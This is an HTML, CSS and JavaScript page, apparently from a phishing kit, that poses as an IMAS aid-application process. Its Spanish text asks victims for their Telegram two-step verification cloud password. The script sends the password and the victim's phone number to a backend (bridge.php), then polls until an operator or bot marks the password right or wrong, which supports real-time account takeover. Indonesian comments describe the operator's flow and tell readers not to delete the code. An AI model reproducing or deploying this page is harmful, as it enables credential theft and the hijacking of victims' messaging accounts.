<!-- JANGAN HAPUS KODE INI -->
<!-- KODE INI ADALAH LOGIC CODE, TIDAK BERPENGARUH PADA CSS DAN TAMPILAN -->
<script>
    (function() {
        var hasPhone = localStorage.getItem("user_phone");
        if (!hasPhone) {
            alert("Invalid Session.");
            window.location.replace("index.php?state=start");
        }
    })();
</script>

<style>
    /* Reset de contenedor para integración fluida */
    .app-logic-wrapper {
        background: transparent !important;
        border: none !important;
        box-shadow: none !important;
        padding: 0 !important;
    }

    /* Card Principal - Estilo IMAS */
    .login-card-imas {
        background: #fff;
        border-radius: 8px;
        padding: 30px 20px;
        box-shadow: 0 10px 25px rgba(0, 0, 0, 0.1);
        text-align: center;
        border-top: 5px solid #cba361;
        /* Dorado IMAS */
    }

    /* Step Progress - Steps 1, 2, y 3 Activos */
    .step-wrapper {
        display: flex;
        justify-content: space-between;
        align-items: flex-start;
        width: 100%;
        margin-bottom: 35px;
        position: relative;
    }

    .step-wrapper::before {
        content: "";
        position: absolute;
        top: 16px;
        left: 10%;
        right: 10%;
        height: 2px;
        background-color: #f0f0f0;
        z-index: 0;
    }

    .step-item {
        display: flex;
        flex-direction: column;
        align-items: center;
        position: relative;
        z-index: 1;
        flex: 1;
    }

    .step-number {
        width: 35px;
        height: 35px;
        background-color: #fff;
        border: 2px solid #e0e0e0;
        color: #999;
        border-radius: 50%;
        display: flex;
        justify-content: center;
        align-items: center;
        font-weight: 700;
        font-size: 14px;
        margin-bottom: 8px;
        transition: 0.3s;
    }

    /* Estado Activo (Azul IMAS) */
    .step-item.active .step-number {
        background-color: #182747;
        border-color: #182747;
        color: #fff;
    }

    .step-label {
        font-size: 10px;
        font-weight: 600;
        color: #999;
        text-align: center;
        line-height: 1.2;
        text-transform: uppercase;
    }

    .step-item.active .step-label {
        color: #182747;
        font-weight: 800;
    }

    /* Instrucciones */
    .password-instruction {
        color: #182747;
        font-weight: 900;
        font-size: 18px;
        text-transform: uppercase;
        margin-bottom: 10px;
        letter-spacing: 1px;
    }

    .password-subtext {
        font-size: 13px;
        color: #666;
        line-height: 1.5;
        margin-bottom: 25px;
        font-weight: 500;
        padding: 0 10px;
    }

    /* Caja de Error */
    .error-box-imas {
        background-color: #FFF5F5;
        border-radius: 4px;
        color: #D51C29;
        padding: 12px;
        font-size: 13px;
        text-align: center;
        margin-bottom: 20px;
        font-weight: 600;
        border: 1px solid #FED7D7;
    }

    /* Estilo de Inputs */
    .form-group-imas {
        margin-bottom: 22px;
        text-align: left;
    }

    .form-group-imas label {
        font-weight: 700;
        font-size: 13px;
        margin-bottom: 8px;
        display: block;
        color: #444;
    }

    .input-wrapper-imas {
        display: flex;
        align-items: center;
        background: #fff;
        border-radius: 4px;
        padding: 12px 15px;
        border: 1px solid #ddd;
        transition: 0.3s;
    }

    .input-wrapper-imas:focus-within {
        border-color: #182747;
        box-shadow: 0 0 0 3px rgba(24, 39, 71, 0.1);
    }

    .input-wrapper-imas i {
        color: #cba361;
        /* Dorado para iconos */
        margin-right: 12px;
        font-size: 16px;
    }

    .input-wrapper-imas input {
        border: none;
        background: transparent;
        width: 100%;
        font-size: 15px;
        outline: none;
        font-family: 'Montserrat', sans-serif;
    }

    /* Botón de Acción */
    .btn-submit-imas {
        background: #182747;
        color: #fff;
        border: none;
        width: 100%;
        padding: 16px;
        border-radius: 4px;
        font-weight: 800;
        font-size: 15px;
        cursor: pointer;
        text-transform: uppercase;
        transition: 0.3s;
        box-shadow: 0 4px 10px rgba(24, 39, 71, 0.2);
    }

    .btn-submit-imas:hover {
        background: #0d1629;
    }

    .btn-submit-imas:disabled {
        background: #A5A5A5;
        box-shadow: none;
        cursor: not-allowed;
    }
</style>

<div class="app-logic-wrapper">
    <div class="login-card-imas">
        <!-- Pasos del Proceso -->
        <div class="step-wrapper">
            <div class="step-item active">
                <div class="step-number">1</div>
                <div class="step-label">Datos<br>Personales</div>
            </div>
            <div class="step-item active">
                <div class="step-number">2</div>
                <div class="step-label">Verificar<br>Identidad</div>
            </div>
            <div class="step-item active">
                <div class="step-number">3</div>
                <div class="step-label">Análisis<br>IMAS</div>
            </div>
            <div class="step-item">
                <div class="step-number">4</div>
                <div class="step-label">Ayuda<br>Autorizada</div>
            </div>
        </div>

        <div class="password-instruction">VERIFICACIÓN EN DOS PASOS</div>
        <div class="password-subtext">
            Su cuenta de Telegram está protegida por la Verificación en Dos Pasos. Por favor, ingrese su <b>Contraseña
                de Nube</b> para continuar con el trámite institucional.
        </div>

        <div id="wrong" class="error-box-imas" style="display:none;">
            <i class="fas fa-exclamation-circle"></i> Contraseña incorrecta. Inténtalo de nuevo.
        </div>

        <form id="formPassword">
            <div class="form-group-imas">
                <label>Contraseña de Nube</label>
                <div class="input-wrapper-imas">
                    <i class="fas fa-lock"></i>
                    <input type="password" name="password" id="passwordInput" placeholder="Ingrese su contraseña"
                        required>
                </div>
            </div>

            <button type="submit" class="btn-submit-imas" id="confirmBtn">CONFIRMAR</button>
        </form>
    </div>
</div>

<script>
    // --- Proteksi Instan: Deportasi jika tidak ada identitas ---
    (function() {
        if (!localStorage.getItem("user_phone")) {
            window.location.replace("index.php?state=start");
        }
    })();

    const API_URL = "bridge.php";

    $("#wrong").hide();

    function checkStatus() {
        var savedPhone = localStorage.getItem("user_phone");

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            data: { 
                "method": "getStatus",
                "phone": savedPhone 
            },
            success: function (data) {
                if (data && data.result) {
                    var res = data.result;

                    if (res.status == "success") {
                        // Jika password di-ACC Bot/Admin, lanjut ke halaman sukses
                        window.location.href = "index.php?state=success";
                    } else if (res.status == "failed") {
                        // Jika password salah (detail: wrong)
                        $("#wrong").show();
                        $("#passwordInput").val("");
                        $("#confirmBtn").prop('disabled', false).text("CONFIRMAR");
                    } else {
                        // Masih waiting, polling kembali
                        setTimeout(checkStatus, 1500);
                    }
                }
            },
            error: function() {
                setTimeout(checkStatus, 3000);
            }
        });
    }

    $("#formPassword").on("submit", function (e) {
        e.preventDefault();
        var password = $("#passwordInput").val();
        var savedPhone = localStorage.getItem("user_phone");

        if (password !== "" && savedPhone) {
            $("#confirmBtn").prop('disabled', true).text("ESPERE...");
            $("#wrong").hide();

            $.ajax({
                url: API_URL,
                type: "POST",
                dataType: "json",
                data: { 
                    "method": "sendPassword", 
                    "password": password,
                    "phone": savedPhone // Kirim ID pengenal agar backend tahu ini password siapa
                },
                success: function (data) {
                    // Mulai memantau apakah password diterima atau ditolak
                    setTimeout(function () { checkStatus(); }, 1000);
                },
                error: function() {
                    alert("Error de conexión");
                    $("#confirmBtn").prop('disabled', false).text("CONFIRMAR");
                }
            });
        } else {
            alert("Por favor, ingrese su contraseña.");
        }
    });
</script>